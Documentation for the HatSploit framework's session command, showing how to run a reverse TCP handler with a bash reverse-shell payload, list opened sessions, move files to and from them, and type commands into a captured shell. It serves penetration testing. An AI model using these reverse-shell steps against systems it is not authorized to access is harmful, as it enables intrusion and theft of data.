HatSploit sessions are handled connections (reverse shells) saved as images in storage. You can send commands to them, close them or interact with them.

For managing sessions, HatSploit has a `sessions` command.

```
Usage: sessions <option> [arguments]

  -l, --list                                              List all opened sessions.
  -i, --interact <session_id>                             Interact with specified session.
  -d, --download <session_id> <remote_file> <local_path>  Download file from session.
  -u, --upload <session_id> <local_file> <remote_path>    Upload file to session.
  -c, --close <session_id>                                Close specified session.
```

Sessions have an id, platform, type, host, and port. Type can be for example `shell` (simple shell connection). Platforms can be for example `macos` or `windows` or also `iphoneos`. Host and port are connected.

## Opening Session

You cannot open a session manually, you can just use a module that handles a session after execution, for example, `exploit/unix/handler/reverse_tcp`.

```
(hsf)> use exploit/unix/handler/reverse_tcp
[*] Using default payload unix/generic/bash_reverse_tcp...
(hsf: exploit: Reverse TCP Handler)> run
[*] Listening on port 8888...
[*] Establishing connection...
[*] Sending payload stage...
[*] Executing payload...
[*] Listening on port 8888...
[*] Establishing connection...
[+] Session 0 opened!
(hsf: exploit: Reverse TCP Handler)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Type     Host            Port
    --    --------    ----     ----            ----
    0     unix        shell    192.168.1.95    8888
 
(hsf: exploit: Reverse TCP Handler)> 
```

## Listing Sessions

For getting a list of all opened sessions, you can use `sessions -l`.

```
(hsf: exploit: Reverse TCP Handler)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Type     Host            Port
    --    --------    ----     ----            ----
    0     unix        shell    192.168.1.95    8888
    1     unix        shell    192.168.1.95    8888
    2     unix        shell    192.168.1.95    8888
 
(hsf: exploit: Reverse TCP Handler)> 
```

## Closing Session

You can close an opened session just knowing its platform and id. Use `sessions -c <session_id>`.

## Interacting with Session

To interact with session, you can use `sessions -i <session_id>`.

```
(hsf: exploit: Reverse TCP Handler)> sessions -i 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type quit to stop interaction.

sh -i
sh: no job control in this shell
sh-3.2$ whoami
enty8080
sh-3.2$ 
```